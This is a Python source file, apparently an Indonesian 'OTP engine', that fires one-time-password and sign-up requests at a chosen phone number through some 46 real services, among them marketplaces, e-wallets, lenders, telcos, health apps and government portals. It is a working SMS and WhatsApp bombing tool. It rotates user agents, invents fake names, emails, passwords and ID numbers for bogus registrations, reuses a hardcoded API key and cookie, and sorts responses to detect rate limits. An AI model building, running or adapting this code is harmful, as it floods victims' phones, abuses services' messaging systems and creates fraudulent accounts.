# -*- coding: utf-8 -*-
"""
CTX OTP Engine
Creator: seth query
Platform definitions, phone normalization, user-agent pool, request handlers.
"""

import os
import random
import string
import threading
import uuid

import requests

# ═══════════════════════════════════════════════════════════
# USER AGENT POOL
# ═══════════════════════════════════════════════════════════

USER_AGENTS = [
    "Mozilla/5.0 (Linux; Android 14; Pixel 8 Pro) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 13; SM-S9080) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.1 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_2 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Linux; Android 14; CPH2581) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.6099.144 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 14; V2338) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.6045.163 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 13; SM-A5460) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.6099.43 Mobile Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) CriOS/120.0.6099.119 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Linux; Android 14; SM-S911B) AppleWebKit/537.36 (KHTML, like Gecko) SamsungBrowser/23.0 Chrome/115.0.5790.166 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 13; RMX3740) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.6045.163 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; arm_64; Android 14; CPH2449) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.6099.144 YaBrowser/23.12.2.93 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 14; 23021RAAEG) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.6099.43 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 14; Pixel 7a) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.6099.144 Mobile Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36",
]

def ua():
    return random.choice(USER_AGENTS)

# ═══════════════════════════════════════════════════════════
# PHONE HELPERS
# ═══════════════════════════════════════════════════════════

def normalize(phone):
    if not phone:
        return ''
    n = str(phone).strip().replace(' ', '').replace('-', '').replace('+', '')
    if n.startswith('08'):
        return '62' + n[1:]
    if n.startswith('8'):
        return '62' + n
    if n.startswith('62'):
        return n
    return ''

def fmt08(p):
    return '0' + p[2:] if p.startswith('62') else p

def fmtplus(p):
    return '+' + p if not p.startswith('+') else p

def fmtphone(p):
    if p.startswith('62'): return p[2:]
    if p.startswith('+62'): return p[3:]
    if p.startswith('0'): return p[1:]
    return p

def rnd_name():
    return 'User' + ''.join(random.choices(string.ascii_lowercase + string.digits, k=5))

def rnd_email():
    return f"{''.join(random.choices(string.ascii_lowercase, k=7))}{random.randint(100,999)}@gmail.com"

IP_CACHE = {"ip": None, "done": threading.Event()}

def _fetch_ip():
    try:
        IP_CACHE["ip"] = requests.get('https://api.ipify.org', timeout=5).text.strip()
    except Exception:
        IP_CACHE["ip"] = '127.0.0.1'
    IP_CACHE["done"].set()

def get_ip():
    if IP_CACHE["ip"]:
        return IP_CACHE["ip"]
    if not IP_CACHE["done"].is_set():
        IP_CACHE["done"].wait(0.3)
    return IP_CACHE["ip"] or '127.0.0.1'

threading.Thread(target=_fetch_ip, daemon=True).start()

TIMEOUT = 15

# ═══════════════════════════════════════════════════════════
# OTP HANDLERS
# ═══════════════════════════════════════════════════════════

# ─── E-COMMERCE ───

def otp_tokopedia(p62):
    try:
        return requests.post(
            'https://accounts.tokopedia.com/otp/call?type=register',
            headers={"User-Agent": ua(), "Content-Type": "application/json",
                     "Origin": "https://www.tokopedia.com"},
            json={"phone": fmt08(p62), "type": "register"},
            timeout=TIMEOUT
        )
    except Exception: return None

def otp_shopee(p62):
    try:
        return requests.post(
            'https://shopee.co.id/api/v4/account/register/otp/send',
            headers={"User-Agent": ua(), "Content-Type": "application/json",
                     "Origin": "https://shopee.co.id"},
            json={"phone": fmt08(p62), "channel": "sms"},
            timeout=TIMEOUT
        )
    except Exception: return None

def otp_bukalapak(p62):
    try:
        return requests.post(
            'https://api.bukalapak.com/v2/authentications.json',
            headers={"User-Agent": ua(), "Content-Type": "application/json",
                     "Origin": "https://www.bukalapak.com"},
            json={"phone": fmt08(p62), "type": "registration"},
            timeout=TIMEOUT
        )
    except Exception: return None

def otp_lazada(p62):
    try:
        return requests.post(
            'https://member.lazada.co.id/api/auth/otp/send',
            headers={"User-Agent": ua(), "Content-Type": "application/json",
                     "Origin": "https://www.lazada.co.id"},
            json={"phone": fmt08(p62), "type": "sms"},
            timeout=TIMEOUT
        )
    except Exception: return None

def otp_sociolla(p62):
    try:
        return requests.post(
            'https://www.sociolla.com/api/v1/auth/otp/send',
            headers={"User-Agent": ua(), "Content-Type": "application/json",
                     "Origin": "https://www.sociolla.com"},
            json={"phone": fmt08(p62)},
            timeout=TIMEOUT
        )
    except Exception: return None

def otp_ralali(p62):
    try:
        return requests.post(
            'https://www.ralali.com/api/v2/auth/otp',
            headers={"User-Agent": ua(), "Content-Type": "application/json",
                     "Origin": "https://www.ralali.com"},
            json={"phone_number": fmt08(p62)},
            timeout=TIMEOUT
        )
    except Exception: return None

def otp_bonusbelanja(p62):
    try:
        return requests.post(
            'https://www.bonusbelanja.com/api/auth/registration/app',
            headers={"User-Agent": ua(), "Content-Type": "application/json",
                     "Origin": "https://www.bonusbelanja.com",
                     "Referer": "https://www.bonusbelanja.com/register/"},
            json={"phone": p62, "name": "User", "agreeTnc": True, "agreeContact": True},
            timeout=TIMEOUT
        )
    except Exception: return None

def otp_matahari(p62):
    try:
        return requests.post(
            'https://matahari-backend-prod.matahari.com/api/auth/register',
            headers={"User-Agent": ua(), "Content-Type": "application/json",
                     "Origin": "https://matahari.com"},
            json={
                "emailAddress": rnd_email(), "name": "User",
                "mobileCountryCode": "", "mobileNumber": fmt08(p62),
                "birthDate": "2000-01-01", "genderId": "1",
                "password": 'Pass' + ''.join(random.choices(string.ascii_letters + string.digits, k=6)) + '@1',
                "cardNumber": "", "referralCode": "", "salesmanId": "",
                "pickupStoreCode": "", "marketingCode": "",
            },
            timeout=TIMEOUT
        )
    except Exception: return None

# ─── TRANSPORTASI ───

def otp_gojek(p62):
    try:
        return requests.post(
            'https://api.gojekapi.com/v4/customers/login_with_phone',
            headers={"User-Agent": ua(), "Content-Type": "application/json",
                     "Origin": "https://gojek.com"},
            json={"phone": fmtplus(p62)},
            timeout=TIMEOUT
        )
    except Exception: return None

def otp_grab(p62):
    try:
        return requests.post(
            'https://api.grab.com/grabid/v1/phone/otp',
            headers={"User-Agent": ua(), "Content-Type": "application/json",
                     "Origin": "https://grab.com"},
            json={"phone": fmt08(p62), "countryCode": "ID"},
            timeout=TIMEOUT
        )
    except Exception: return None

def otp_traveloka(p62):
    try:
        return requests.post(
            'https://api.traveloka.com/v2/auth/otp/send',
            headers={"User-Agent": ua(), "Content-Type": "application/json",
                     "Origin": "https://www.traveloka.com"},
            json={"phone": fmt08(p62)},
            timeout=TIMEOUT
        )
    except Exception: return None

def otp_tiket(p62):
    try:
        return requests.post(
            'https://api.tiket.com/v1/auth/otp/request',
            headers={"User-Agent": ua(), "Content-Type": "application/json",
                     "Origin": "https://www.tiket.com"},
            json={"phoneNumber": fmt08(p62)},
            timeout=TIMEOUT
        )
    except Exception: return None

def otp_pegipegi(p62):
    try:
        return requests.post(
            'https://api.pegipegi.com/v1/auth/otp/request',
            headers={"User-Agent": ua(), "Content-Type": "application/json",
                     "Origin": "https://www.pegipegi.com"},
            json={"phone": fmt08(p62)},
            timeout=TIMEOUT
        )
    except Exception: return None

# ─── FINTECH / E-WALLET ───

def otp_ovo(p62):
    try:
        return requests.post(
            'https://api.ovo.id/v1.1/api/auth/customer/login2FA',
            headers={"User-Agent": ua(), "Content-Type": "application/json",
                     "Origin": "https://ovo.id"},
            json={"mobile": fmt08(p62), "action": "send_otp"},
            timeout=TIMEOUT
        )
    except Exception: return None

def otp_dana(p62):
    try:
        return requests.post(
            'https://api.dana.id/member/otp/send',
            headers={"User-Agent": ua(), "Content-Type": "application/json",
                     "Origin": "https://www.dana.id"},
            json={"phoneNumber": fmt08(p62)},
            timeout=TIMEOUT
        )
    except Exception: return None

def otp_linkaja(p62):
    try:
        return requests.post(
            'https://api.linkaja.id/api/v1/auth/otp/request',
            headers={"User-Agent": ua(), "Content-Type": "application/json",
                     "Origin": "https://linkaja.id"},
            json={"phone": fmt08(p62), "type": "registration"},
            timeout=TIMEOUT
        )
    except Exception: return None

def otp_flip(p62):
    try:
        return requests.post(
            'https://flip.id/api/v2/auth/otp/request',
            headers={"User-Agent": ua(), "Content-Type": "application/json",
                     "Origin": "https://flip.id"},
            json={"phone_number": fmt08(p62)},
            timeout=TIMEOUT
        )
    except Exception: return None

def otp_jenius(p62):
    try:
        return requests.post(
            'https://api.jenius.com/v3/customer/otp/send',
            headers={"User-Agent": ua(), "Content-Type": "application/json",
                     "Origin": "https://www.jenius.com"},
            json={"phone": fmt08(p62), "channel": "sms"},
            timeout=TIMEOUT
        )
    except Exception: return None

# ─── PINJOL ───

def otp_kredivo(p62):
    try:
        return requests.post(
            'https://api.kredivo.com/api/v2/user/otp/request',
            headers={"User-Agent": ua(), "Content-Type": "application/json",
                     "Origin": "https://kredivo.com"},
            json={"phone": fmt08(p62), "type": "login"},
            timeout=TIMEOUT
        )
    except Exception: return None

def otp_akulaku(p62):
    try:
        return requests.post(
            'https://api.akulaku.com/api/v2/otp/send',
            headers={"User-Agent": ua(), "Content-Type": "application/json",
                     "Origin": "https://www.akulaku.com"},
            json={"phone": fmt08(p62), "action": "register"},
            timeout=TIMEOUT
        )
    except Exception: return None

def otp_kreditpintar(p62):
    try:
        return requests.post(
            'https://api.kreditpintar.com/v1/auth/otp',
            headers={"User-Agent": ua(), "Content-Type": "application/json",
                     "Origin": "https://kreditpintar.com"},
            json={"mobile": fmt08(p62)},
            timeout=TIMEOUT
        )
    except Exception: return None

def otp_julo(p62):
    try:
        return requests.post(
            'https://api.julo.co.id/v1/auth/otp/request',
            headers={"User-Agent": ua(), "Content-Type": "application/json",
                     "Origin": "https://www.julo.co.id"},
            json={"phone_number": fmt08(p62)},
            timeout=TIMEOUT
        )
    except Exception: return None

# ─── SOSMED / PLATFORM ───

def otp_tiktok(p62):
    try:
        return requests.post(
            'https://api.tiktok.com/passport/mobile/send_code/',
            headers={"User-Agent": ua(), "Content-Type": "application/json",
                     "Origin": "https://www.tiktok.com"},
            json={"mobile": fmtplus(p62), "type": "sms"},
            timeout=TIMEOUT
        )
    except Exception: return None

def otp_vidio(p62):
    try:
        return requests.post(
            'https://www.vidio.com/api/v1/auth/otp/send',
            headers={"User-Agent": ua(), "Content-Type": "application/json",
                     "Origin": "https://www.vidio.com"},
            json={"phone": fmt08(p62)},
            timeout=TIMEOUT
        )
    except Exception: return None

def otp_codapay(p62):
    try:
        return requests.post(
            'https://api.codapay.com/v1/auth/otp',
            headers={"User-Agent": ua(), "Content-Type": "application/json",
                     "Origin": "https://codapay.com"},
            json={"phone": fmt08(p62)},
            timeout=TIMEOUT
        )
    except Exception: return None

# ─── TELEKOMUNIKASI ───

def otp_telkomsel(p62):
    try:
        return requests.post(
            'https://api.telkomsel.com/api/v1/auth/otp/request',
            headers={"User-Agent": ua(), "Content-Type": "application/json",
                     "Origin": "https://www.telkomsel.com"},
            json={"phone": fmt08(p62)},
            timeout=TIMEOUT
        )
    except Exception: return None

def otp_indosat(p62):
    try:
        return requests.post(
            'https://api.myim3.id/v1/auth/otp/send',
            headers={"User-Agent": ua(), "Content-Type": "application/json",
                     "Origin": "https://myim3.id"},
            json={"phone": fmt08(p62)},
            timeout=TIMEOUT
        )
    except Exception: return None

def otp_xl(p62):
    try:
        return requests.post(
            'https://api.xlaxiata.co.id/api/v1/auth/otp/request',
            headers={"User-Agent": ua(), "Content-Type": "application/json",
                     "Origin": "https://www.xl.co.id"},
            json={"phone": fmt08(p62)},
            timeout=TIMEOUT
        )
    except Exception: return None

def otp_smartfren(p62):
    try:
        return requests.post(
            'https://api.smartfren.com/v1/auth/otp/request',
            headers={"User-Agent": ua(), "Content-Type": "application/json",
                     "Origin": "https://www.smartfren.com"},
            json={"phone": fmt08(p62)},
            timeout=TIMEOUT
        )
    except Exception: return None

# ─── KESEHATAN ───

def otp_halodoc(p62):
    try:
        return requests.post(
            'https://api.halodoc.com/v1/auth/otp/send',
            headers={"User-Agent": ua(), "Content-Type": "application/json",
                     "Origin": "https://www.halodoc.com"},
            json={"phone_number": fmt08(p62)},
            timeout=TIMEOUT
        )
    except Exception: return None

def otp_alodokter(p62):
    try:
        return requests.post(
            'https://api.alodokter.com/v1/auth/otp/request',
            headers={"User-Agent": ua(), "Content-Type": "application/json",
                     "Origin": "https://www.alodokter.com"},
            json={"phone": fmt08(p62)},
            timeout=TIMEOUT
        )
    except Exception: return None

def otp_klikdokter(p62):
    try:
        return requests.post(
            'https://api.klikdokter.com/v1/auth/otp/request',
            headers={"User-Agent": ua(), "Content-Type": "application/json",
                     "Origin": "https://www.klikdokter.com"},
            json={"phone": fmt08(p62)},
            timeout=TIMEOUT
        )
    except Exception: return None

# ─── EDUKASI ───

def otp_ruangguru(p62):
    try:
        return requests.post(
            'https://api.ruangguru.com/v1/auth/otp/send',
            headers={"User-Agent": ua(), "Content-Type": "application/json",
                     "Origin": "https://www.ruangguru.com"},
            json={"phone": fmt08(p62)},
            timeout=TIMEOUT
        )
    except Exception: return None

def otp_zenius(p62):
    try:
        return requests.post(
            'https://api.zenius.net/v2/auth/otp/request',
            headers={"User-Agent": ua(), "Content-Type": "application/json",
                     "Origin": "https://www.zenius.net"},
            json={"phone": fmt08(p62)},
            timeout=TIMEOUT
        )
    except Exception: return None

# ─── ORIGINAL ENGINE ───

def otp_internetrakyat(p62):
    try:
        return requests.post(
            'https://internetrakyat.id/api/app/auth/send-otp-register',
            headers={
                "User-Agent": ua(), "Accept": "application/json, text/plain, */*",
                "Content-Type": "application/json", "x-api-key": "280999!FTTH",
                "Origin": "https://internetrakyat.id",
                "Referer": "https://internetrakyat.id/auth/register",
            },
            json={"phone_number": fmt08(p62)},
            timeout=TIMEOUT
        )
    except Exception: return None

def otp_hrsbre(p62):
    import requests as req
    sess = req.Session()
    base = "https://career.hrs-bre.site"
    try:
        g = sess.get(f"{base}/auth/sign_up", headers={"User-Agent": ua()}, timeout=TIMEOUT)
        if g.status_code != 200: return g
    except Exception: return None
    boundary = "----WebKitFormBoundary" + ''.join(random.choices(string.ascii_letters + string.digits, k=16))
    nik = ''.join(random.choices(string.digits, k=16))
    pw = "Aa1" + ''.join(random.choices(string.ascii_letters + string.digits, k=7))
    body = (
        f"--{boundary}\r\nContent-Disposition: form-data; name=\"nik\"\r\n\r\n{nik}\r\n"
        f"--{boundary}\r\nContent-Disposition: form-data; name=\"email\"\r\n\r\n{rnd_email()}\r\n"
        f"--{boundary}\r\nContent-Disposition: form-data; name=\"whatsapp\"\r\n\r\n{fmt08(p62)}\r\n"
        f"--{boundary}\r\nContent-Disposition: form-data; name=\"username\"\r\n\r\n{''.join(random.choices(string.ascii_letters, k=8))}\r\n"
        f"--{boundary}\r\nContent-Disposition: form-data; name=\"password\"\r\n\r\n{pw}\r\n"
        f"--{boundary}--\r\n"
    )
    try:
        return sess.post(f"{base}/auth/sign_up_action",
                         headers={"User-Agent": ua(), "Content-Type": f"multipart/form-data; boundary={boundary}",
                                  "Origin": base, "Referer": f"{base}/auth/sign_up"},
                         data=body, timeout=TIMEOUT)
    except Exception: return None

def otp_tuneup(p62):
    name = ''.join(random.choices(string.ascii_lowercase, k=8))
    try:
        return requests.post(
            'https://api.tuneup.id/v1/mitra/register/send-otp',
            headers={"User-Agent": ua(), "Origin": "https://dashboard.tuneup.id",
                     "Referer": "https://dashboard.tuneup.id/",
                     "Accept": "application/json, text/plain, */*"},
            data={
                "company_name": "PT " + name.capitalize(), "owner_name": name.capitalize(),
                "address": ''.join(random.choices(string.ascii_letters + string.digits, k=10)),
                "email": rnd_email(), "phone_number": fmt08(p62),
                "province_code": "32", "city_code": "32.04",
                "subscription_id": "undefined", "channel": "whatsapp",
                "agreement": "true", "service_categories[]": "3",
            },
            timeout=TIMEOUT
        )
    except Exception: return None

def otp_rumah123(p62):
    try:
        return requests.post(
            'https://www.rumah123.com/api/otp/request-otp',
            headers={
                "User-Agent": ua(), "Accept": "application/json, text/plain, */*",
                "Content-Type": "application/json;charset=UTF-8",
                "Origin": "https://www.rumah123.com",
                "Referer": "https://www.rumah123.com/user/login",
                "base-url-core": "https://www.rumah123.com",
            },
            json={
                "cancelledRequestId": str(uuid.uuid4()), "ipAddress": get_ip(),
                "phoneNumber": p62, "portalId": 1, "type": "WHATSAPP",
                "url": "https://www.rumah123.com/user/login",
            },
            timeout=TIMEOUT
        )
    except Exception: return None

def otp_klook(p62):
    try:
        return requests.post(
            'https://www.klook.com/v2/userapisrv/public/verification/code/send?trace_id=' + str(uuid.uuid4()),
            headers={
                "User-Agent": ua(), "Content-Type": "application/json",
                "x-platform": "mobile", "x-klook-market": "global", "version": "5.6",
                "Origin": "https://www.klook.com",
            },
            json={
                "action": "login_register", "type": 1, "rcv": fmtplus(p62),
                "is_resend": False,
                "payload": {"mobile": fmtplus(p62), "term_ids": [330], "mobile_token": "", "invite_code": ""},
                "_rc": "", "rcv_token": "",
            },
            timeout=TIMEOUT
        )
    except Exception: return None

def otp_duniagames(p62):
    try:
        return requests.post(
            'https://api.duniagames.co.id/api/user/api/v2/user/send-otp',
            headers={
                "User-Agent": ua(), "Content-Type": "application/json",
                "Origin": "https://duniagames.co.id",
                "x-device": "85d3da46-4d56-4675-90fc-e27926c56de1",
            },
            json={"phoneNumber": fmtplus(p62), "userName": fmtphone(p62)},
            timeout=TIMEOUT
        )
    except Exception: return None

def otp_paper(p62):
    try:
        return requests.post(
            'https://register.paper.id/api/v1/auth/register/send-otp',
            headers={
                "User-Agent": ua(), "Content-Type": "application/json",
                "Origin": "https://paper.id",
                "x-paper-user-agent": "multiverse/2.54.1 mobile_web (android) chrome",
            },
            json={"phone": p62, "method": "whatsapp", "registered_by": "flutter mweb"},
            timeout=TIMEOUT
        )
    except Exception: return None

def otp_planetban(p62):
    try:
        return requests.post(
            'https://api.planetban.com/website/customer/request-otp',
            headers={"User-Agent": ua(), "Content-Type": "application/json",
                     "Origin": "https://planetban.com",
                     "Referer": "https://planetban.com/register"},
            json={
                "name": rnd_name(), "phone": fmt08(p62), "email": rnd_email(),
                "password": "Pass" + ''.join(random.choices(string.digits, k=4)) + "!",
                "purpose": "register", "channel": "whatsapp", "method": "whatsapp"
            },
            timeout=TIMEOUT
        )
    except Exception: return None

def otp_sidemang(p62):
    try:
        return requests.post(
            'https://sidemang.palembang.go.id/api/users/register/send-otp',
            headers={"User-Agent": ua(), "Content-Type": "application/json",
                     "Origin": "https://sidemang.palembang.go.id"},
            json={"phoneNumber": fmt08(p62), "email": rnd_email()},
            timeout=TIMEOUT
        )
    except Exception: return None

def otp_ptsp_kemenag(p62):
    digits = ''.join(random.choices(string.digits, k=3))
    letters = ''.join(random.choices(string.ascii_letters, k=3))
    try:
        return requests.post(
            'https://dev-ptsp.kemenag.go.id/api/auth/register',
            headers={"User-Agent": ua(), "Content-Type": "application/json",
                     "Origin": "https://dev-ptsp.kemenag.go.id"},
            json={
                "nama": rnd_name(), "wa": fmt08(p62), "email": rnd_email(),
                "password": 'Pass' + digits + letters + '$',
            },
            timeout=TIMEOUT
        )
    except Exception: return None

def otp_auto2000(p62):
    try:
        return requests.post(
            'https://auto2000.co.id/api/customer/v1/saphybris/whatsapp/generate-otp',
            headers={"User-Agent": ua(), "Content-Type": "application/json",
                     "Origin": "https://auto2000.co.id"},
            cookies={
                "system_token": "UeRmUjEnH5N9FEWf1lEAFDqcJ9w",
            },
            json={"phoneNumber": fmt08(p62), "isCheckOtpLimit": True,
                  "uniqueID": fmt08(p62), "isLogin": False},
            timeout=TIMEOUT
        )
    except Exception: return None

def otp_hainaya(p62):
    reg_url = "https://app.hainaya.id/api/onboarding/register"
    h = {"User-Agent": ua(), "Content-Type": "application/json",
         "Origin": "https://app.hainaya.id", "Referer": "https://app.hainaya.id/onboard"}
    prefix = random.choice(['Tst', 'Coba', 'Uji', 'Test', 'Demo', 'Sample'])
    mid = ''.join(random.choices(string.ascii_lowercase, k=random.randint(3, 6)))
    bname = prefix + mid.capitalize() + str(random.randint(10, 999))
    ph = fmt08(p62)
    try:
        r = requests.post(reg_url, headers=h, json={
            "business_name": bname, "vertical": "salon",
            "vendor_type": "nail_salon", "business_phone": ph,
            "owner_name": rnd_name(), "owner_phone": ph, "channel": "whatsapp"
        }, timeout=TIMEOUT)
        if r.status_code in (403, 409):
            h2 = {**h, "Referer": "https://app.hainaya.id/login"}
            return requests.post("https://app.hainaya.id/api/auth/login", headers=h2,
                                 json={"phone_number": ph, "channel": "whatsapp"}, timeout=TIMEOUT)
        return r
    except Exception: return None

# ═══════════════════════════════════════════════════════════
# PLATFORM REGISTRY — kategori + label
# ═══════════════════════════════════════════════════════════

PLATFORMS = [
    # E-Commerce
    ("Tokopedia",       otp_tokopedia,      "E-Commerce"),
    ("Shopee",          otp_shopee,         "E-Commerce"),
    ("Bukalapak",       otp_bukalapak,      "E-Commerce"),
    ("Lazada",          otp_lazada,         "E-Commerce"),
    ("Sociolla",        otp_sociolla,       "E-Commerce"),
    ("Ralali",          otp_ralali,         "E-Commerce"),
    ("BonusBelanja",    otp_bonusbelanja,   "E-Commerce"),
    ("Matahari",        otp_matahari,       "E-Commerce"),
    # Transportasi & Travel
    ("Gojek",           otp_gojek,          "Transport"),
    ("Grab",            otp_grab,           "Transport"),
    ("Traveloka",       otp_traveloka,      "Transport"),
    ("Tiket.com",       otp_tiket,          "Transport"),
    ("PegiPegi",        otp_pegipegi,       "Transport"),
    # Fintech / E-Wallet
    ("OVO",             otp_ovo,            "Fintech"),
    ("DANA",            otp_dana,           "Fintech"),
    ("LinkAja",         otp_linkaja,        "Fintech"),
    ("Flip",            otp_flip,           "Fintech"),
    ("Jenius",          otp_jenius,         "Fintech"),
    # Pinjaman Online
    ("Kredivo",         otp_kredivo,        "Pinjol"),
    ("Akulaku",         otp_akulaku,        "Pinjol"),
    ("KreditPintar",    otp_kreditpintar,   "Pinjol"),
    ("JULO",            otp_julo,           "Pinjol"),
    # Sosmed / Platform
    ("TikTok",          otp_tiktok,         "Platform"),
    ("Vidio",           otp_vidio,          "Platform"),
    ("CodaPay",         otp_codapay,        "Platform"),
    ("DuniaGames",      otp_duniagames,     "Platform"),
    # Telekomunikasi
    ("Telkomsel",       otp_telkomsel,      "Telco"),
    ("Indosat",         otp_indosat,        "Telco"),
    ("XL Axiata",       otp_xl,             "Telco"),
    ("Smartfren",       otp_smartfren,      "Telco"),
    # Kesehatan
    ("Halodoc",         otp_halodoc,        "Health"),
    ("Alodokter",       otp_alodokter,      "Health"),
    ("KlikDokter",      otp_klikdokter,     "Health"),
    # Edukasi
    ("Ruangguru",       otp_ruangguru,      "Edukasi"),
    ("Zenius",          otp_zenius,         "Edukasi"),
    # Misc / Original
    ("Internet Rakyat", otp_internetrakyat, "Misc"),
    ("HRS-BRE",         otp_hrsbre,         "Misc"),
    ("TuneUp",          otp_tuneup,         "Misc"),
    ("Rumah123",        otp_rumah123,        "Misc"),
    ("Klook",           otp_klook,          "Misc"),
    ("Paper.id",        otp_paper,          "Misc"),
    ("PlanetBan",       otp_planetban,      "Misc"),
    ("SIDEMANG",        otp_sidemang,       "Misc"),
    ("PTSP Kemenag",    otp_ptsp_kemenag,   "Misc"),
    ("Auto2000",        otp_auto2000,       "Misc"),
    ("Hainaya",         otp_hainaya,        "Misc"),
]

def verdict(resp):
    if resp is None:
        return "TIMEOUT", "timeout / connection failed"
    code = resp.status_code
    body = (resp.text or "")[:200].replace('\r', ' ').replace('\n', ' ')
    low = body.lower()
    if any(k in low for k in ["rate limit", "too many", "limit", "exceeded",
                               "banned", "blocked", "tunggu 1x24", "throttle"]):
        return "LIMIT", f"({code}) {body[:60]}"
    if code in (200, 201, 202):
        return "SUCCESS", f"({code}) ok"
    return "FAIL", f"({code}) {body[:60]}"
